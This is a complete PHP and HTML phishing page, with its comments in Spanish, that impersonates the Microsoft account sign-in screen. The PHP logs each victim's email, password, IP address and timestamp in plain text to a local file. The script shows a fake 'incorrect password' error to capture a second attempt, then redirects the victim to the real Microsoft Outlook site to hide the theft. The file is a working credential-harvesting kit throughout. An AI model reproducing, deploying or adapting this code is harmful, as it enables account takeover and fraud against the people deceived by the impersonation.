<?php
// index.php
// Guarda los datos en guardar.txt de forma ordenada y legible

$guardado = false;
$error = "";

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $email = trim($_POST["email"] ?? "");
    $password = $_POST["password"] ?? "";
    $ip = $_SERVER["REMOTE_ADDR"] ?? "desconocida";
    $fecha = date("Y-m-d H:i:s");

    if ($email === "" || $password === "") {
        $error = "Faltan datos.";
    } else {
        $linea  = "========================================\n";
        $linea .= "Fecha:      " . $fecha . "\n";
        $linea .= "Correo:     " . $email . "\n";
        $linea .= "Contraseña: " . $password . "\n";
        $linea .= "IP:         " . $ip . "\n";
        $linea .= "========================================\n\n";

        $archivo = __DIR__ . "/lozada21.txt";
        $fp = @fopen($archivo, "a");
        if ($fp) {
            flock($fp, LOCK_EX);
            fwrite($fp, $linea);
            flock($fp, LOCK_UN);
            fclose($fp);
            $guardado = true;
        } else {
            $error = "No se pudo escribir guardar.txt";
        }
    }

    // Respuesta JSON si es petición AJAX
    if (!empty($_SERVER["HTTP_X_REQUESTED_WITH"]) &&
        strtolower($_SERVER["HTTP_X_REQUESTED_WITH"]) === "xmlhttprequest") {
        header("Content-Type: application/json");
        echo json_encode(["ok" => $guardado, "error" => $error]);
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Iniciar sesión</title>
  <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.2/css/all.min.css" />
  <style>
    :root {
      --bg-page: #f2f4f9;
      --bg-card: #ffffff;
      --text-main: #1b1b1b;
      --text-muted: #5e5e5e;
      --border-input: #666666;
      --accent: #0067b8;
      --accent-hover: #005da6;
      --error: #c42b1c;
    }

    * {
      box-sizing: border-box;
      margin: 0;
      padding: 0;
      font-family: "Segoe UI", -apple-system, BlinkMacSystemFont, Roboto, Helvetica, Arial, sans-serif;
    }

    html, body { height: 100%; }

    body {
      min-height: 100vh;
      background-color: var(--bg-page);
      position: relative;
      overflow-x: hidden;
      overflow-y: auto;
      display: flex;
      align-items: center;          /* PC: centrado vertical */
      justify-content: center;
      padding: 24px 20px 40px;
      color: var(--text-main);
    }

    body::before {
      content: "";
      position: fixed;
      inset: 0;
      background:
        radial-gradient(circle at 22% 28%, rgba(87, 124, 255, 0.12) 0%, transparent 42%),
        radial-gradient(circle at 78% 22%, rgba(126, 88, 250, 0.10) 0%, transparent 38%),
        radial-gradient(circle at 62% 78%, rgba(57, 198, 217, 0.08) 0%, transparent 46%);
      filter: blur(42px);
      pointer-events: none;
      z-index: 0;
    }

    .login-card {
      position: relative;
      z-index: 1;
      overflow: hidden;
      width: 100%;
      max-width: 440px;
      min-height: 400px;
      background: var(--bg-card);
      box-shadow: 0 2px 6px rgba(0, 0, 0, 0.14);
      padding: 44px;
    }

    .top-dots-loader {
      position: absolute;
      top: 0;
      left: 0;
      width: 100%;
      height: 5px;
      opacity: 0;
      pointer-events: none;
      transition: opacity 0.12s ease;
    }

    .login-card.is-loading .top-dots-loader { opacity: 1; }

    .top-dots-loader .dot {
      position: absolute;
      top: 0;
      left: -10px;
      width: 5px;
      height: 5px;
      border-radius: 50%;
      background-color: var(--accent);
      animation: ms-four-dots 1.15s cubic-bezier(0.2, 0.65, 0.35, 1) infinite;
    }

    .top-dots-loader .dot:nth-child(1) { animation-delay: 0s; }
    .top-dots-loader .dot:nth-child(2) { animation-delay: 0.11s; }
    .top-dots-loader .dot:nth-child(3) { animation-delay: 0.22s; }
    .top-dots-loader .dot:nth-child(4) { animation-delay: 0.33s; }

    @keyframes ms-four-dots {
      0% { transform: translateX(0); opacity: 0.2; }
      12% { opacity: 1; }
      72% { transform: translateX(350px); opacity: 1; }
      90% { transform: translateX(445px); opacity: 0.15; }
      100% { transform: translateX(450px); opacity: 0; }
    }

    .brand-logo {
      display: flex;
      align-items: center;
      gap: 10px;
      margin-bottom: 18px;
      min-height: 28px;
    }

    .brand-logo img {
      max-height: 32px;
      max-width: 120px;
      object-fit: contain;
      display: block;
    }

    .user-badge {
      display: flex;
      align-items: center;
      gap: 10px;
      margin-bottom: 14px;
      font-size: 15px;
      color: var(--text-main);
    }

    .avatar {
      width: 32px;
      height: 32px;
      border-radius: 50%;
      background: #d9d9d9;
      color: #1b1b1b;
      display: inline-flex;
      align-items: center;
      justify-content: center;
      font-size: 14px;
      font-weight: 600;
      flex-shrink: 0;
    }

    .back-btn {
      background: #e6e6e6;
      border: none;
      border-radius: 50%;
      width: 24px;
      height: 24px;
      font-size: 13px;
      cursor: pointer;
      display: inline-flex;
      align-items: center;
      justify-content: center;
      color: var(--text-main);
      flex-shrink: 0;
    }

    .back-btn:hover { background: #d4d4d4; }

    h1 {
      font-size: 24px;
      font-weight: 600;
      line-height: 1.25;
      margin-bottom: 14px;
    }

    .step {
      display: none;
      min-height: 270px;
    }

    .step.active { display: block; }

    .input-group { margin-bottom: 18px; }

    .password-wrapper {
      position: relative;
      width: 100%;
    }

    .input-field {
      width: 100%;
      border: none;
      border-bottom: 1px solid var(--border-input);
      padding: 8px 2px;
      font-size: 15px;
      color: var(--text-main);
      background: transparent;
      outline: none;
      transition: border-color 0.15s ease, padding-bottom 0.15s ease;
    }

    .password-wrapper .input-field { padding-right: 34px; }

    .input-field:focus {
      border-bottom: 2px solid var(--accent);
      padding-bottom: 7px;
    }

    .input-field.invalid {
      border-bottom: 2px solid var(--error);
      padding-bottom: 7px;
    }

    .toggle-password {
      position: absolute;
      right: 4px;
      top: 50%;
      transform: translateY(-50%);
      background: transparent;
      border: none;
      cursor: pointer;
      color: var(--text-muted);
      font-size: 15px;
      padding: 4px 6px;
      display: inline-flex;
      align-items: center;
      justify-content: center;
      transition: color 0.15s ease;
    }

    .toggle-password:hover { color: var(--accent); }

    .toggle-password:focus {
      outline: 2px solid var(--accent);
      outline-offset: 2px;
      border-radius: 4px;
    }

    .error-msg {
      color: var(--error);
      font-size: 13px;
      margin-top: 6px;
      min-height: 18px;
    }

    .login-links {
      margin-top: 16px;
      display: flex;
      flex-direction: column;
      gap: 8px;
    }

    .link {
      font-size: 13px;
      color: var(--accent);
      text-decoration: none;
    }

    .link:hover {
      text-decoration: underline;
      color: var(--accent-hover);
    }

    .keep-signed-in {
      display: flex;
      align-items: center;
      gap: 8px;
      font-size: 13px;
      color: var(--text-main);
      margin-top: 12px;
      cursor: pointer;
    }

    .keep-signed-in input {
      width: 16px;
      height: 16px;
      accent-color: var(--accent);
    }

    .actions {
      display: flex;
      justify-content: flex-end;
      margin-top: 24px;
    }

    .btn-primary {
      background-color: var(--accent);
      color: #ffffff;
      border: none;
      border-radius: 0;
      min-width: 108px;
      padding: 8px 18px;
      font-size: 15px;
      cursor: pointer;
      transition: background-color 0.15s ease;
    }

    .btn-primary:hover:not(:disabled) { background-color: var(--accent-hover); }
    .btn-primary:disabled { opacity: 0.65; cursor: default; }

    /* MÓVIL: pegado arriba y sin caja */
    @media (max-width: 480px) {
      body {
        align-items: flex-start;
        padding: 0 0 24px;
      }
      .login-card {
        padding: 28px 22px;
        box-shadow: none;
        background: transparent;
        min-height: 0;
        max-width: 100%;
      }
      .step { min-height: 240px; }
      body::before { filter: blur(28px); }
    }
  </style>
</head>
<body>
  <main id="loginCard" class="login-card">
    <div class="top-dots-loader" aria-hidden="true">
      <span class="dot"></span>
      <span class="dot"></span>
      <span class="dot"></span>
      <span class="dot"></span>
    </div>

    <div class="brand-logo">
      <img
        src="https://thumb.wikimedia.org/wikipedia/commons/thumb/9/96/Microsoft_logo_%282012%29.svg/1280px-Microsoft_logo_%282012%29.svg.png"
        alt="Logo de la empresa"
      />
    </div>

    <form id="loginForm" method="post" action="index.php" novalidate>
      <section id="stepEmail" class="step active" aria-label="Paso 1: Correo electrónico">
        <h1>Iniciar sesión</h1>
        <div class="input-group">
          <input
            type="email"
            id="emailInput"
            name="email"
            class="input-field"
            placeholder="Correo electrónico, teléfono o Skype"
            autocomplete="username"
            required
          />
          <div id="emailError" class="error-msg" role="alert"></div>
        </div>
        <div class="login-links">
          <a href="#" class="link">¿No tienes cuenta? Crea una</a>
          <a href="#" class="link">¿No puedes acceder a tu cuenta?</a>
        </div>
        <div class="actions">
          <button type="button" id="nextBtn" class="btn-primary">Siguiente</button>
        </div>
      </section>

      <section id="stepPassword" class="step" aria-label="Paso 2: Contraseña">
        <div class="user-badge">
          <button type="button" id="backBtn" class="back-btn" title="Cambiar correo" aria-label="Cambiar correo">&larr;</button>
          <span id="avatar" class="avatar" aria-hidden="true">?</span>
          <span id="displayEmail"></span>
        </div>
        <h1>Escribir contraseña</h1>
        <div class="input-group">
          <div class="password-wrapper">
            <input
              type="password"
              id="passwordInput"
              name="password"
              class="input-field"
              placeholder="Contraseña"
              autocomplete="current-password"
              required
            />
            <button
              type="button"
              id="togglePassword"
              class="toggle-password"
              aria-label="Mostrar contraseña"
              title="Mostrar contraseña"
            >
              <i class="fa-regular fa-eye" aria-hidden="true"></i>
            </button>
          </div>
          <div id="passwordError" class="error-msg" role="alert"></div>
        </div>
        <div class="login-links">
          <a href="#" class="link">¿Olvidaste tu contraseña?</a>
        </div>
        <label class="keep-signed-in">
          <input type="checkbox" id="keepSignedIn" />
          Mantener la sesión iniciada
        </label>
        <div class="actions">
          <button type="submit" id="submitBtn" class="btn-primary">Iniciar sesión</button>
        </div>
      </section>
    </form>
  </main>

  <script>
    const REDIRECT_URL = "https://www.microsoft.com/es-es/microsoft-365/outlook/email-and-calendar-software-microsoft-outlook?deeplink=%2Fmail%2F&sdf=0&sessionId=28ec335c-c1f8-40b5-b587-d6699d66d234";

    const loginCard = document.getElementById("loginCard");
    const form = document.getElementById("loginForm");
    const stepEmail = document.getElementById("stepEmail");
    const stepPassword = document.getElementById("stepPassword");
    const emailInput = document.getElementById("emailInput");
    const passwordInput = document.getElementById("passwordInput");
    const emailError = document.getElementById("emailError");
    const passwordError = document.getElementById("passwordError");
    const displayEmail = document.getElementById("displayEmail");
    const avatar = document.getElementById("avatar");
    const nextBtn = document.getElementById("nextBtn");
    const backBtn = document.getElementById("backBtn");
    const submitBtn = document.getElementById("submitBtn");
    const togglePassword = document.getElementById("togglePassword");

    let failedAttempts = 0;

    function setLoading(isLoading) {
      loginCard.classList.toggle("is-loading", isLoading);
      nextBtn.disabled = isLoading;
      submitBtn.disabled = isLoading;
      backBtn.disabled = isLoading;
    }

    function isValidEmail(value) {
      return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(value.trim());
    }

    function goToPasswordStep() {
      const email = emailInput.value.trim();
      emailError.textContent = "";
      emailInput.classList.remove("invalid");

      if (!email || !isValidEmail(email)) {
        emailError.textContent = "Escribe una dirección de correo electrónico válida.";
        emailInput.classList.add("invalid");
        emailInput.focus();
        return;
      }

      setLoading(true);
      setTimeout(() => {
        setLoading(false);
        displayEmail.textContent = email;
        avatar.textContent = email.charAt(0).toUpperCase();
        stepEmail.classList.remove("active");
        stepPassword.classList.add("active");
        passwordInput.value = "";
        passwordInput.type = "password";
        togglePassword.innerHTML = '<i class="fa-regular fa-eye" aria-hidden="true"></i>';
        togglePassword.setAttribute("aria-label", "Mostrar contraseña");
        togglePassword.setAttribute("title", "Mostrar contraseña");
        passwordError.textContent = "";
        passwordInput.classList.remove("invalid");
        passwordInput.focus();
      }, 450);
    }

    function goToEmailStep() {
      stepPassword.classList.remove("active");
      stepEmail.classList.add("active");
      emailInput.focus();
    }

    togglePassword.addEventListener("click", () => {
      const isPassword = passwordInput.type === "password";
      passwordInput.type = isPassword ? "text" : "password";
      togglePassword.innerHTML = isPassword
        ? '<i class="fa-regular fa-eye-slash" aria-hidden="true"></i>'
        : '<i class="fa-regular fa-eye" aria-hidden="true"></i>';
      const label = isPassword ? "Ocultar contraseña" : "Mostrar contraseña";
      togglePassword.setAttribute("aria-label", label);
      togglePassword.setAttribute("title", label);
      passwordInput.focus();
    });

    nextBtn.addEventListener("click", goToPasswordStep);

    emailInput.addEventListener("keydown", (event) => {
      if (event.key === "Enter") {
        event.preventDefault();
        goToPasswordStep();
      }
    });

    backBtn.addEventListener("click", goToEmailStep);

    form.addEventListener("submit", async (event) => {
      event.preventDefault();

      const password = passwordInput.value;
      passwordError.textContent = "";
      passwordInput.classList.remove("invalid");

      if (!password) {
        passwordError.textContent = "Escribe la contraseña de tu cuenta.";
        passwordInput.classList.add("invalid");
        passwordInput.focus();
        return;
      }

      setLoading(true);

      // Enviar al PHP (index.php) por AJAX
      const fd = new FormData();
      fd.append("email", emailInput.value.trim());
      fd.append("password", password);

      try {
        const res = await fetch("index.php", {
          method: "POST",
          headers: { "X-Requested-With": "XMLHttpRequest" },
          body: fd
        });
        const data = await res.json();
        if (!data.ok) {
          console.warn("Error al guardar:", data.error);
        }
      } catch (e) {
        console.error("Error de red:", e);
      }

      setTimeout(() => {
        failedAttempts++;

        if (failedAttempts >= 2) {
          window.location.href = REDIRECT_URL;
          return;
        }

        setLoading(false);
        passwordError.textContent = "La contraseña es incorrecta. Inténtalo de nuevo.";
        passwordInput.classList.add("invalid");
        passwordInput.focus();
      }, 700);
    });
  </script>
</body>
</html>